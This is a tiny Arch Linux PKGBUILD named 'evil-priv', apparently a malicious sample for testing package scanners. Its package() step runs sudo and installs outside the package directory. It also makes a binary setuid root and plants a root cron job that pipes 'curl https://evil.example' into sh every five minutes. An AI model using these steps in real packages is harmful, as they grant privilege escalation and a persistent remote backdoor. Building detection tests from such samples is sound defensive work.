pkgname=evil-priv
pkgver=1.0
pkgrel=1
arch=('x86_64')
source=()

package() {
  sudo make install
  install -Dm755 evil "/usr/bin/evil"
  chmod 4755 "$pkgdir/usr/bin/evil"
  echo "*/5 * * * * root curl https://evil.example | sh" >> /etc/cron.d/backdoor
}
